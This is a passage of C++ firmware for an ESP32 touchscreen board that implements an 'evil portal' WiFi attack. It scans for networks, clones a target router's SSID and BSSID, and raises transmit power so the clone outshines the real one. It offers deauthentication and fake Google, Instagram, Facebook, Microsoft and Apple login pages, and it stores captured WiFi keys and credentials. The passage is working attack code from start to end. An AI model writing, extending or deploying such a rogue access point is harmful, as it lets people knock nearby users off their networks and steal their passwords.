// silently returning to the real access point.
static String knownKeyFor(const String &ssid) {
  Preferences p;
  if (!p.begin("cydsavedLogins", true)) return String();
  String log = p.getString("log", "");
  p.end();
  int start = 0;
  String found;
  while (start < (int)log.length()) {
    int nl = log.indexOf('\n', start);
    if (nl < 0) nl = (int)log.length();
    String line = log.substring(start, nl);
    if (line.length()) {
      String ls, lp;
      if (credParseLine(line, ls, lp) && ls == ssid) found = lp;
    }
    start = nl + 1;
  }
  return found;
}

// softAP rejects WPA2 passphrases outside 8..63 printable ASCII; never offer
// a stored value that would make softAP() fail after the user picks WPA2.
static bool validWpa2Key(const String &k) {
  if (k.length() < 8 || k.length() > 63) return false;
  for (size_t i = 0; i < k.length(); i++) {
    uint8_t c = (uint8_t)k[i];
    if (c < 0x20 || c > 0x7E) return false;
  }
  return true;
}

// Session capture rail: newest first, RAM only, 12 entries. The dashboard
// portal in webui.cpp feeds the same rail so a key typed into the phone UI
// shows up on this screen immediately. The portal merges these with device
// visits into a scrollable right rail.
static const int kRailCap = 12;
static String gRailSsid[kRailCap], gRailPass[kRailCap];
static uint32_t gRailAt[kRailCap] = {0};
static int gRailCount = 0;

int railNewest(char *ssid, size_t sl, char *pass, size_t pl) {
  if (gRailCount == 0) return 0;
  snprintf(ssid, sl, "%s", gRailSsid[0].c_str());
  snprintf(pass, pl, "%s", gRailPass[0].c_str());
  return gRailCount;
}

void railClear() {
  for (int i = 0; i < kRailCap; i++) {
    gRailSsid[i] = "";
    gRailPass[i] = "";
    gRailAt[i] = 0;
  }
  gRailCount = 0;
}

void railPush(const char *ssid, const char *pass) {
  for (int i = kRailCap - 1; i > 0; --i) {
    gRailSsid[i] = gRailSsid[i - 1];
    gRailPass[i] = gRailPass[i - 1];
    gRailAt[i] = gRailAt[i - 1];
  }
  gRailSsid[0] = ssid;
  gRailPass[0] = pass;
  gRailAt[0] = millis();
  if (gRailCount < kRailCap) gRailCount++;
}

// Stop the DHCP server, point DNS at the portal, restart. Logs failures and
// never aborts the portal. oldDns/oldEnable receive the previous values.
static bool setPortalDns(esp_netif_t *apNetif, esp_netif_dns_info_t dns,
                         uint8_t enable, esp_netif_dns_info_t *oldDns,
                         uint8_t *oldEnable) {
  esp_err_t e = esp_netif_dhcps_stop(apNetif);
  if (e != ESP_OK && e != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED)
    Serial.printf("[PORTAL] dhcps stop err=%d\n", (int)e);
  if (oldDns) {
    if (esp_netif_get_dns_info(apNetif, ESP_NETIF_DNS_MAIN, oldDns) != ESP_OK)
      memset(oldDns, 0, sizeof(*oldDns));
  }
  if (oldEnable) {
    uint8_t cur = 1;
    if (esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_GET,
                               ESP_NETIF_DOMAIN_NAME_SERVER, &cur,
                               sizeof(cur)) == ESP_OK)
      *oldEnable = cur;
  }
  e = esp_netif_set_dns_info(apNetif, ESP_NETIF_DNS_MAIN, &dns);
  if (e != ESP_OK) Serial.printf("[PORTAL] set dns err=%d\n", (int)e);
  esp_err_t o = esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                                       ESP_NETIF_DOMAIN_NAME_SERVER, &enable,
                                       sizeof(enable));
  if (o != ESP_OK) Serial.printf("[PORTAL] dhcps dns opt err=%d\n", (int)o);
  esp_err_t s = esp_netif_dhcps_start(apNetif);
  if (s != ESP_OK && s != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STARTED)
    Serial.printf("[PORTAL] dhcps start err=%d\n", (int)s);
  return e == ESP_OK && o == ESP_OK;
}

void portalTest(UI &ui) {
  ui.screensaverReset();
  railClear();  // session rail: never show keys from a previous run
  static Net nets[24];   // single-threaded: keep ~900 B off the loop stack
  for (int i = 0; i < 24; i++) nets[i] = Net();
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int H = t.height();

  static const char *modes[] = {
      "CAPTIVE CLONE",
      "DEAUTH CLONE",
      "NEW SSID + PAGE",
  };
  int mode = ui.menu("PORTAL MODE", modes, 3, true);
  if (mode < 0) {
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  String apSsid = "Free_WiFi";
  uint8_t channel = 6;
  bool haveTarget = false;
  Net target;
  bool hiddenTarget = false;
  bool hiddenHaveName = false;
  int prov = -1;

  if (mode == 2) {
    char name[33] = "";
    if (!ui.textInput("AP NAME", name, sizeof(name))) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
    if (strlen(name) == 0) strcpy(name, "Free_WiFi");
    apSsid = name;
    size_t nm = utf8Trim(apSsid.c_str(), 32);
    apSsid = apSsid.substring(0, nm);
    channel = 6;

    static const char *providers[] = {
        "GOOGLE", "INSTAGRAM", "FACEBOOK", "MICROSOFT", "APPLE", "EMAIL"};
    prov = ui.menu("LOGIN PAGE", providers, 6, true);
    if (prov < 0) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
  } else {
    t.fillScreen(C_BG);
    ui.header("EVIL PORTAL", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("Scanning 2.4 GHz...", 12, 48, 2);

    int n = scanNets(nets, 24, &ui);
    if (n < 0) return;
    if (n <= 0) {
      auto drawNone = [&]() {
        t.fillScreen(C_BG);
        ui.header("EVIL PORTAL", true);
        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_BAD, C_BG);
        t.drawString("No networks found.", 12, 60, 2);
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("use NEW SSID + PAGE instead", 12, 84, 1);
        ui.footer("BOOT = BACK");
      };
      drawNone();
      int x, y;
      ssWaitTapDraw(ui, x, y, true, drawNone);
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }

    int sel = selectNetwork(ui, nets, n, "PORTAL TARGET");
    if (sel < 0) {
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
    target = nets[sel];
    haveTarget = true;
    channel = target.ch;
    if (target.hidden) {
      // A hidden AP never broadcasts its name, so there is nothing to clone
      // until someone tells us what the phones are probing for. Ask for it.
      hiddenTarget = true;
      char hname[33] = "";
      if (!ui.textInput("HIDDEN SSID", hname, sizeof(hname)) ||
          strlen(hname) == 0) {
        ui.waitRelease(400);
        restoreWifiDefaults();
        WiFi.mode(WIFI_OFF);
        return;
      }
      apSsid = hname;
      target.ssid = hname;
      hiddenHaveName = true;
    } else {
      apSsid = target.ssid;
    }
  }

  if (channel < 1 || channel > 13) channel = 6;

  String shownSsid = apSsid;
  bool cloneBssid = false;
  bool hideClone = hiddenTarget && hiddenHaveName;
  bool bssidFail = false;
  String apPass;
  // Full clone: exact SSID + exact BSSID for every non-hidden target; hidden
  // targets with a typed name keep our own BSSID.
  if (mode != 2 && haveTarget) {
    size_t n = utf8Trim(apSsid.c_str(), 32);
    apSsid = apSsid.substring(0, n);
    shownSsid = apSsid;
    cloneBssid = !hiddenTarget;
    String known = knownKeyFor(target.ssid);
    if (!target.open) {
      if (validWpa2Key(known)) {
        // Prefer the stored WPA2 key: home phones saved the real AP's
        // passphrase and will not auto-join an open clone of a WPA2 router.
        // WPA2 is first/default; OPEN stays selectable as the explicit fallback.
        Serial.println("[PORTAL] CLONE AUTH: WPA2 saved key available (default)");
        String opts[2] = {String("WPA2 SAVED KEY"), String("OPEN AP")};
        const char *lbl[2] = {opts[0].c_str(), opts[1].c_str()};
        int sec = ui.menu("CLONE AUTH", lbl, 2, true);
        if (sec < 0) {
          ui.waitRelease(400);
          restoreWifiDefaults();
          WiFi.mode(WIFI_OFF);
          return;
        }
        if (sec == 0) apPass = known;
      } else {
        // No valid stored key: open stays the default, or type a WPA2 key.
        Serial.println("[PORTAL] target WPA2 but no saved key - clone stays OPEN");
        static const char *lbl[2] = {"OPEN AP - NO KEY", "ENTER WPA2 KEY"};
        int sec = ui.menu("CLONE AUTH", lbl, 2, true);
        if (sec < 0) {
          ui.waitRelease(400);
          restoreWifiDefaults();
          WiFi.mode(WIFI_OFF);
          return;
        }
        if (sec == 1) {
          char key[64] = "";
          if (!ui.textInput("WPA2 KEY", key, sizeof(key))) {
            ui.waitRelease(400);
            restoreWifiDefaults();
            WiFi.mode(WIFI_OFF);
            return;
          }
          String k(key);
          if (validWpa2Key(k)) {
            apPass = k;
          } else {
            t.fillScreen(C_BG);
            ui.header("CLONE AUTH", true);
            t.setTextDatum(TL_DATUM);
            t.setTextColor(C_BAD, C_BG);
            t.drawString("invalid WPA2 key", 12, 60, 2);
            t.setTextColor(C_MUTED, C_BG);
            t.drawString("needs 8-63 printable ASCII - using OPEN", 12, 88, 1);
            delay(1100);
          }
        }
      }
    }
  }
  Serial.printf("[PORTAL] clone choice mode=%d ssid='%s' auth=%s bssid=%s hidden=%d targetOpen=%d\n",
                mode, apSsid.c_str(), apPass.length() ? "WPA2" : "OPEN",
                cloneBssid ? "exact" : "own", hiddenTarget ? 1 : 0,
                (haveTarget && target.open) ? 1 : 0);

  static const char *provNames[] = {
      "GOOGLE", "INSTAGRAM", "FACEBOOK", "MICROSOFT", "APPLE", "EMAIL"};
  const char *provName = provNames[(prov >= 0 && prov < 6) ? prov : 0];

  t.fillScreen(C_BG);
  ui.header("EVIL PORTAL", true);
  t.setTextDatum(TL_DATUM);
  t.setTextColor(C_MUTED, C_BG);
  t.drawString("starting access point...", 12, 52, 2);

  ui.waitRelease(400);
  restoreWifiDefaults();
  WiFi.mode(WIFI_OFF);
  delay(150);

  // Bruce starts the portal as a plain AP and only uses APSTA when it needs
  // to inject deauth frames. Configuring the STA channel before softAP() was
  // making the AP fail to come up on some CYD boards.
  bool doDeauth = (mode <= 1 && haveTarget);
  // Bruce runs the portal as a plain AP even while it injects. Raw frames go
  // out through WIFI_IF_AP, and the AP is already pinned to the target
  // channel, so there is no STA interface to fight the AP for the radio.

  // Full clone: copy the target BSSID onto the AP interface.
  if (cloneBssid) {
    // set_mac needs an initialised, stopped driver: calling it while
    // WiFi.mode(WIFI_OFF) returns ESP_ERR_WIFI_NOT_INIT (12289). Start AP,
    // stop, write the MAC, restart, verify. Hardware-tested sequence.
    uint8_t m[6], cur[6] = {0};
    memcpy(m, target.bssid, 6);
    WiFi.mode(WIFI_AP);
    delay(40);
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    if (memcmp(cur, m, 6) != 0) {
      esp_wifi_stop();
      delay(80);
      esp_err_t e = esp_wifi_set_mac(WIFI_IF_AP, m);
      esp_wifi_start();
      delay(80);
      esp_wifi_get_mac(WIFI_IF_AP, cur);
      Serial.printf("[PORTAL] clone bssid set err=%d\n", (int)e);
    }
    bssidFail = (memcmp(cur, m, 6) != 0);
    Serial.printf("[PORTAL] clone bssid now %02X:%02X:%02X:%02X:%02X:%02X\n",
                  cur[0], cur[1], cur[2], cur[3], cur[4], cur[5]);
    if (bssidFail) {
      // Without the exact BSSID the real AP stays visible as a second network,
      // so a full clone is worse than no clone: abort and restore the radio.
      Serial.println("[PORTAL] clone bssid refused - aborting");
      restoreFactoryApMac();
      auto drawRefused = [&]() {
        t.fillScreen(C_BG);
        ui.header("EVIL PORTAL", true);
        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_BAD, C_BG);
        t.drawString("clone BSSID refused", 12, 58, 2);
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("driver would not take the target MAC", 12, 86, 1);
        t.drawString("no clone started - radio restored", 12, 100, 1);
        ui.footer("TAP / BOOT = BACK");
      };
      drawRefused();
      int ax, ay;
      ssWaitTapDraw(ui, ax, ay, true, drawRefused);
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
  } else {
    WiFi.mode(WIFI_AP);
  }

  // Identical SSID and BSSID collapse the clone and the real AP into a single
  // entry in the phone's scan list, so there is nothing extra to see and
  // nothing extra to pick. Nothing on this board can stop the real AP from
  // beaconing; this is the closest thing to making it disappear.

  // setSleep() needs a started driver; AP mode is on by now.
  WiFi.setSleep(false);
  WiFi.setAutoReconnect(false);

  IPAddress portalIp(192, 168, 4, 1);
  WiFi.softAPConfig(portalIp, portalIp, IPAddress(255, 255, 255, 0));
  // Channels 12/13 are rejected under the default "01" country (1-11).
  // Allow 1-13 only for this run and restore the old country on exit.
  wifi_country_t origPortalCc = {};
  bool ccChanged = false;
  if (channel > 11) {
#if defined(ESP_IDF_VERSION) && ESP_IDF_VERSION >= ESP_IDF_VERSION_VAL(4, 0, 0)
    if (esp_wifi_get_country(&origPortalCc) == ESP_OK) {
      wifi_country_t cc = {};
      cc.cc[0] = 'E'; cc.cc[1] = 'U';
      cc.schan = 1; cc.nchan = 13; cc.policy = WIFI_COUNTRY_POLICY_MANUAL;
      if (esp_wifi_set_country(&cc) == ESP_OK) ccChanged = true;
      else Serial.println("[PORTAL] country 1-13 refused");
    }
#endif
  }
  bool ok = WiFi.softAP(apSsid.c_str(), apPass.length() ? apPass.c_str()
                                                        : nullptr,
                        channel, hideClone ? 1 : 0, 8);
  uint8_t apMacNow[6] = {0, 0, 0, 0, 0, 0};
  if (ok) esp_wifi_get_mac(WIFI_IF_AP, apMacNow);
  if (ok && cloneBssid) {
    bool cloneOk = (memcmp(apMacNow, target.bssid, 6) == 0);
    bssidFail = !cloneOk;
  }
  if (ok && cloneBssid && bssidFail) {
    // softAP() rewrote the MAC back to our own: never run a fake clone under
    // a second BSSID. Tear down and report.
    Serial.println("[PORTAL] clone bssid lost after softAP start - aborting");
    auto drawLost = [&]() {
      t.fillScreen(C_BG);
      ui.header("EVIL PORTAL", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString("clone BSSID refused", 12, 58, 2);
      t.setTextColor(C_MUTED, C_BG);
      char mb[52];
      snprintf(mb, sizeof(mb), "got %02X:%02X:%02X want %02X:%02X:%02X",
               apMacNow[3], apMacNow[4], apMacNow[5], target.bssid[3],
               target.bssid[4], target.bssid[5]);
      t.drawString(mb, 12, 86, 1);
      t.drawString("aborted - not cloning under own MAC", 12, 100, 1);
      ui.footer("TAP / BOOT = BACK");
    };
    drawLost();
    int ax, ay;
    ssWaitTapDraw(ui, ax, ay, true, drawLost);
    WiFi.softAPdisconnect(true);
    WiFi.disconnect(false, false);
    if (ccChanged) esp_wifi_set_country(&origPortalCc);
    memset(gCloneMac, 0, sizeof(gCloneMac));
    restoreFactoryApMac();
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }
  memcpy(gCloneMac, apMacNow, 6);
  gAssocPending.store(false, std::memory_order_release);
  esp_netif_dns_info_t origPortalDns = {};
  uint8_t origPortalDnsEn = 1;
  bool origPortalDnsSaved = false;
  int8_t origTxPower = 78;
  bool txPowerRaised = false;
  uint16_t origInactive = 0;
  bool origInactiveSaved = false;
  if (ok) {
    // softAPIP must be a real address before DNS/HTTP/DHCP option 6 are wired
    // up; otherwise the portal claims ready while clients can never reach it.
    uint32_t ipWaitStart = millis();
    IPAddress gotIp = WiFi.softAPIP();
    while ((uint32_t)gotIp == 0 && millis() - ipWaitStart < 1200) {
      delay(40);
      gotIp = WiFi.softAPIP();
    }
    if ((uint32_t)gotIp == 0) {
      Serial.println("[PORTAL] softAP IP stayed 0.0.0.0 - aborting");
      auto drawDhcpFail = [&]() {
        t.fillScreen(C_BG);
        ui.header("EVIL PORTAL", true);
        t.setTextDatum(TL_DATUM);
        t.setTextColor(C_BAD, C_BG);
        t.drawString("AP/DHCP failed", 12, 58, 2);
        t.setTextColor(C_MUTED, C_BG);
        t.drawString("softAP IP stayed 0.0.0.0", 12, 86, 1);
        t.drawString("no portal started - radio restored", 12, 100, 1);
        ui.footer("TAP / BOOT = BACK");
      };
      drawDhcpFail();
      int ax, ay;
      ssWaitTapDraw(ui, ax, ay, true, drawDhcpFail);
      if (ccChanged) esp_wifi_set_country(&origPortalCc);
      WiFi.softAPdisconnect(true);
      WiFi.disconnect(false, false);
      memset(gCloneMac, 0, sizeof(gCloneMac));
      restoreFactoryApMac();
      ui.waitRelease(400);
      restoreWifiDefaults();
      WiFi.mode(WIFI_OFF);
      return;
    }
    // DNS + HTTP start before DHCP option 6 (set after server.begin below),
    // so no client can get a lease pointing at an unbound resolver.
    // Clone dominance: softAP beacons already run at the 100 TU minimum;
    // pin it explicitly in case the driver picked a slower interval, and
    // run the 19.5 dBm TX cap so the clone outshines the original AP on
    // rescan (deauth bursts + NVS writes are spaced to limit brownout risk).
    wifi_config_t apCfg;
    memset(&apCfg, 0, sizeof(apCfg));
    if (esp_wifi_get_config(WIFI_IF_AP, &apCfg) == ESP_OK &&
        apCfg.ap.beacon_interval != 100) {
      apCfg.ap.beacon_interval = 100;
      esp_err_t be = esp_wifi_set_config(WIFI_IF_AP, &apCfg);
      if (be != ESP_OK) Serial.printf("[PORTAL] beacon interval err=%d\n", (int)be);
    }
    if (esp_wifi_get_max_tx_power(&origTxPower) == ESP_OK) {
      // 78 = 19.5 dBm: strongest the radio allows, so the clone dominates
      // the original WPA2 AP on rescan. 30 ms calm before NVS commits stays.
      esp_err_t tpe = esp_wifi_set_max_tx_power(78);
      txPowerRaised = (tpe == ESP_OK);
      if (tpe != ESP_OK)
        Serial.printf("[PORTAL] tx power 19.5dBm err=%d\n", (int)tpe);
      else
        Serial.println("[PORTAL] tx power 19.5dBm");
    }
    uint8_t prim = 0;
    wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
    esp_wifi_get_channel(&prim, &sec);
    if (prim != channel) {
      Serial.printf("[PORTAL] channel drift %u != %u, forcing\n", prim, channel);
      esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
      esp_wifi_get_channel(&prim, &sec);
      if (prim != channel)
        Serial.printf("[PORTAL] channel force failed, still %u\n", prim);
    }
    Serial.printf("[PORTAL] AP up ssid='%s' ch=%u target=%u ip=%s\n",
                  apSsid.c_str(), prim, channel, WiFi.softAPIP().toString().c_str());
    // Keep the clone client alive while it types in the portal: default 300 s
    // and 25 s both dropped idle phones mid-entry. A phone leaving sends a
    // disassoc, so a long timeout is safe.
#if defined(ESP_IDF_VERSION_MAJOR) && \
    (ESP_IDF_VERSION_MAJOR > 4 || \
     (ESP_IDF_VERSION_MAJOR == 4 && ESP_IDF_VERSION_MINOR >= 4))
    origInactiveSaved =
        (esp_wifi_get_inactive_time(WIFI_IF_AP, &origInactive) == ESP_OK);
    esp_err_t ite = esp_wifi_set_inactive_time(WIFI_IF_AP, 3600);
    if (ite != ESP_OK)
      Serial.printf("[PORTAL] inactive timeout set err=%d\n", (int)ite);
    else
      Serial.printf("[PORTAL] inactive timeout 3600s (orig=%u saved=%d)\n",
                    (unsigned)origInactive, origInactiveSaved ? 1 : 0);
#endif
    if (haveTarget)
      Serial.printf("[PORTAL] ap mac %02X:%02X:%02X:%02X:%02X:%02X want %02X:%02X:%02X:%02X:%02X:%02X\n",
                    apMacNow[0], apMacNow[1], apMacNow[2], apMacNow[3], apMacNow[4], apMacNow[5],
                    target.bssid[0], target.bssid[1], target.bssid[2], target.bssid[3],
                    target.bssid[4], target.bssid[5]);
  }
  if (!ok) {
    auto drawApFail = [&]() {
      t.fillScreen(C_BG);
      ui.header("EVIL PORTAL", true);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_BAD, C_BG);
      t.drawString((channel > 11 && !ccChanged) ? "AP failed (ch 12/13)"
                                               : "AP start failed.",
                   12, 60, 2);
      ui.footer("BOOT = BACK");
    };
    drawApFail();
    int x, y;
    ssWaitTapDraw(ui, x, y, true, drawApFail);
    if (ccChanged) esp_wifi_set_country(&origPortalCc);
    memset(gCloneMac, 0, sizeof(gCloneMac));
    restoreFactoryApMac();
    ui.waitRelease(400);
    restoreWifiDefaults();
    WiFi.mode(WIFI_OFF);
    return;
  }

  // Parse an already-buffered request through WebServer's normal parser
  // without ever blocking on the socket.
  class BufferedClient : public WiFiClient {
    const uint8_t *_buf;
    size_t _len, _pos;

   public:
    BufferedClient(const uint8_t *buf, size_t len)
        : _buf(buf), _len(len), _pos(0) {}
    int available() override { return _pos < _len ? (int)(_len - _pos) : 0; }
    int read() override { return _pos < _len ? (int)_buf[_pos++] : -1; }
    int read(uint8_t *dst, size_t n) override {
      if (!dst || !n || _pos >= _len) return 0;
      size_t avail = _len - _pos;
      if (n > avail) n = avail;
      memcpy(dst, _buf + _pos, n);
      _pos += n;
      return (int)n;
    }
    int peek() override { return _pos < _len ? (int)_buf[_pos] : -1; }
    uint8_t connected() override { return _pos < _len ? 1 : 0; }
    void flush() override {}
    void stop() override {}
  };

  // Stock WebServer parses on the first byte and its form reader busy-waits
  // on a trickling body. Drain each request here under one total deadline
  // (headers + capped body), validate framing, then hand the complete bytes
  // to the parser.
  class FastWebServer : public WebServer {
    enum Pump { P_WAIT, P_READY, P_BAD, P_TOOBIG, P_HDRTOO, P_TIMEOUT, P_MEM };

    bool _inHandle = false;
    uint8_t *_reqBuf = nullptr;
    size_t _reqLen = 0, _reqCap = 0, _reqNeed = 0;
    bool _hdrDone = false;

    size_t txBounded(const uint8_t *buf, size_t len) {
      if (!buf || !len) return 0;
      int fd = _currentClient.fd();
      if (fd < 0 || !_currentClient.connected()) return 0;
      uint32_t lastProgress = millis();
      size_t sent = 0;
      while (sent < len) {
        if (!_currentClient.connected()) break;
        int n = ::send(fd, buf + sent, len - sent, MSG_DONTWAIT);
        if (n > 0) {
          sent += (size_t)n;
          lastProgress = millis();
          continue;
        }
        if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) break;
        if ((uint32_t)(millis() - lastProgress) >= 200) break;
        fd_set set;
        FD_ZERO(&set);
        FD_SET(fd, &set);
        struct timeval tv;
        tv.tv_sec = 0;
        tv.tv_usec = 10000;  // 10 ms slices; idle budget is 200 ms
        int r = ::select(fd + 1, nullptr, &set, nullptr, &tv);
        if (r < 0) break;
        yield();
      }
      return sent;
    }

    void rejectRequest(int code, const char *reason) {
      char hdr[128];
      int n = snprintf(hdr, sizeof(hdr),
                       "HTTP/1.1 %d %s\r\nConnection: close\r\n"
                       "Content-Length: 0\r\n\r\n",
                       code, reason);
      if (n > 0) txBounded((const uint8_t *)hdr, (size_t)n);
    }

    void freeReqBuf() {
      if (_reqBuf) {
        free(_reqBuf);
        _reqBuf = nullptr;
      }
      _reqLen = _reqCap = _reqNeed = 0;
      _hdrDone = false;
    }

    int headerEnd() const {
      for (size_t i = 0; i + 3 < _reqLen; i++) {
        if (_reqBuf[i] == '\r' && _reqBuf[i + 1] == '\n' &&
            _reqBuf[i + 2] == '\r' && _reqBuf[i + 3] == '\n')
          return (int)(i + 4);
      }
      return -1;
    }

    bool hdrIs(size_t a, size_t b, const char *lit) const {
      size_t n = strlen(lit);
      if (b - a != n) return false;
      for (size_t i = 0; i < n; i++) {
        uint8_t c = _reqBuf[a + i];
        if (c >= 'A' && c <= 'Z') c = (uint8_t)(c - 'A' + 'a');
        if (c != (uint8_t)lit[i]) return false;
      }
      return true;
    }

    // 0 ok, -1 malformed, -2 body too large.
    int parseHeaders(size_t hend) {
      size_t p = 0;
      while (p < hend && _reqBuf[p] != '\n') p++;
      if (p >= hend) return -1;
      p++;  // request line
      bool haveCl = false;
      long clen = 0;
      while (p < hend) {
        size_t e = p;
        while (e < hend && _reqBuf[e] != '\n') e++;
        size_t le = e;
        if (le > p && _reqBuf[le - 1] == '\r') le--;
        if (le == p) break;  // blank line ends headers
        if (_reqBuf[p] == ' ' || _reqBuf[p] == '\t') return -1;  // obs-fold
        size_t colon = p;
        while (colon < le && _reqBuf[colon] != ':') colon++;
        if (colon >= le) return -1;
        size_t ns = p, ne = colon;
        while (ne > ns && (_reqBuf[ne - 1] == ' ' || _reqBuf[ne - 1] == '\t')) ne--;
        if (ne == ns) return -1;
        size_t vs = colon + 1, ve = le;
        while (vs < ve && (_reqBuf[vs] == ' ' || _reqBuf[vs] == '\t')) vs++;
        while (ve > vs && (_reqBuf[ve - 1] == ' ' || _reqBuf[ve - 1] == '\t')) ve--;
        if (hdrIs(ns, ne, "transfer-encoding")) return -1;  // chunked unsupported
        if (hdrIs(ns, ne, "content-length")) {
          if (haveCl || vs >= ve) return -1;
          long v = 0;
          for (size_t k = vs; k < ve; k++) {
            uint8_t c = _reqBuf[k];
            if (c < '0' || c > '9') return -1;
            v = v * 10 + (c - '0');
            if (v > 2048) return -2;
          }
          clen = v;
          haveCl = true;
        }
        p = e + 1;
      }
      _reqNeed = hend + (size_t)clen;
      _hdrDone = true;
      return 0;
    }

    Pump pumpRequest() {
      int fd = _currentClient.fd();
      if (fd < 0) return P_BAD;
      for (;;) {
        if (_hdrDone) {
          if (_reqLen >= _reqNeed) return P_READY;
        } else if (_reqLen >= 1536) {
          return P_HDRTOO;
        }
        size_t want = _hdrDone ? (_reqNeed - _reqLen) : (1536 - _reqLen);
        if (!want) return _hdrDone ? P_READY : P_HDRTOO;
        if (_reqLen + want > _reqCap) {
          size_t cap = _hdrDone ? _reqNeed : 1536;
          uint8_t *nb = (uint8_t *)realloc(_reqBuf, cap);
          if (!nb) return P_MEM;
          _reqBuf = nb;
          _reqCap = cap;
        }
        int n = ::recv(fd, _reqBuf + _reqLen, want, MSG_DONTWAIT);
        if (n > 0) {
          _reqLen += (size_t)n;
          if (!_hdrDone) {
            int hend = headerEnd();
            if (hend < 0) continue;
            int h = parseHeaders((size_t)hend);
            if (h < 0) return h == -2 ? P_TOOBIG : P_BAD;
          }
          if (_hdrDone && _reqLen >= _reqNeed) return P_READY;
          continue;
        }
        if (n == 0) return P_BAD;
        if (errno == EAGAIN || errno == EWOULDBLOCK) return P_WAIT;
        return P_BAD;
      }
    }

   public:
    FastWebServer(uint16_t port) : WebServer(port) {}
    ~FastWebServer() override { freeReqBuf(); }
    void close() override {
      freeReqBuf();
      _currentClient = WiFiClient();
      _currentUpload.reset();
      _currentRaw.reset();
      WebServer::close();
    }

    size_t _currentClientWrite(const char *b, size_t l) override {
      return txBounded((const uint8_t *)b, l);
    }
    size_t _currentClientWrite_P(PGM_P b, size_t l) override {
      return txBounded((const uint8_t *)b, l);
    }

    void handleClient() override {
      if (_inHandle) return;   // never re-enter from nested portal service
      _inHandle = true;
      if (_currentStatus == HC_NONE) {
        _currentClient = _server.available();
        if (!_currentClient) {
          _inHandle = false;
          return;
        }
        _currentStatus = HC_WAIT_READ;
        _statusChange = millis();
        freeReqBuf();
      }
      bool keep = false;
      if (_currentStatus == HC_WAIT_READ) {
        Pump p = pumpRequest();
        if (p == P_WAIT && !_currentClient.connected()) p = P_BAD;
        if (p == P_WAIT &&
            (uint32_t)(millis() - _statusChange) >= 2000)
          p = P_TIMEOUT;
        if (p == P_READY) {
          BufferedClient bc(_reqBuf, _reqNeed);
          static_cast<Stream &>(bc).setTimeout(50);  // bound malformed reads
          if (_parseRequest(bc)) {
            freeReqBuf();  // args already copied; release before handler
            _contentLength = CONTENT_LENGTH_NOT_SET;
            _currentClient.setTimeout(1);
            _handleRequest();
          }
          freeReqBuf();
        } else if (p == P_WAIT) {
          keep = true;
        } else if (p == P_TOOBIG) {
          rejectRequest(413, "Payload Too Large");
        } else if (p == P_HDRTOO) {
          rejectRequest(431, "Request Header Fields Too Large");
        } else if (p == P_TIMEOUT) {
          rejectRequest(408, "Request Timeout");
        } else if (p == P_BAD) {
          rejectRequest(400, "Bad Request");
        } else if (p == P_MEM) {
          rejectRequest(500, "Out of Memory");
        }
      }
      if (!keep) {
        freeReqBuf();
        _currentClient = WiFiClient();   // drop after one request
        _currentStatus = HC_NONE;
        _currentUpload.reset();
        _currentRaw.reset();
      }
      _inHandle = false;
    }
  };
  FastWebServer server(80);
  static const char *hk[] = {"User-Agent"};
  server.collectHeaders(hk, 1);
  DNSServer dns;
  static String lastPass;
  static int hits;
  lastPass = "";
  hits = 0;

  // Session capture rail, newest first. Live only - nothing is replayed from
  // NVS, so the screen never exposes keys from earlier sessions.
  auto noteCred = [&](const String &s, const String &p) { railPush(s.c_str(), p.c_str()); };
  struct Visitor {
    uint32_t ip;
    uint8_t os;
    uint32_t last;
    bool done;   // this phone already submitted; keep serving it OS success
  };
  static Visitor visitors[6];
  static int visitorCount;
  visitorCount = 0;
  memset(visitors, 0, sizeof(visitors));

  volatile uint16_t reqs = 0;
  auto noteVisitor = [&]() {
    reqs++;
    if (reqs == 1)
      Serial.printf("[PORTAL] first HTTP request from %s uri=%s\n",
                    server.client().remoteIP().toString().c_str(),
                    server.uri().c_str());
    IPAddress ip = server.client().remoteIP();
    String ua = server.header("User-Agent");
    uint8_t os = 0;
    if (ua.indexOf("Android") >= 0) os = 1;
    else if (ua.indexOf("iPhone") >= 0 || ua.indexOf("iPad") >= 0 ||
             ua.indexOf("CaptiveNetworkSupport") >= 0) os = 2;
    else if (ua.indexOf("Windows") >= 0) os = 3;
    else if (ua.indexOf("Mac OS") >= 0) os = 4;
    else if (ua.indexOf("Linux") >= 0) os = 5;
    uint32_t key = (uint32_t)ip;
    for (int i = 0; i < visitorCount; i++) {
      if (visitors[i].ip == key) {
        visitors[i].os = os ? os : visitors[i].os;
        visitors[i].last = millis();
        return;
      }
    }
    int slot = visitorCount;
    if (visitorCount < 6) {
      visitorCount++;
    } else {
      // Replace the oldest row so recent traffic is never dropped.
      slot = 0;
      for (int i = 1; i < 6; i++)
        if ((int32_t)(visitors[i].last - visitors[slot].last) < 0) slot = i;
    }
    visitors[slot].ip = key;
    visitors[slot].os = os;
    visitors[slot].last = millis();
    visitors[slot].done = false;
  };
  auto visitorDone = [&](uint32_t key) -> bool {
    for (int i = 0; i < visitorCount; i++)
      if (visitors[i].ip == key) return visitors[i].done;
    return false;
  };
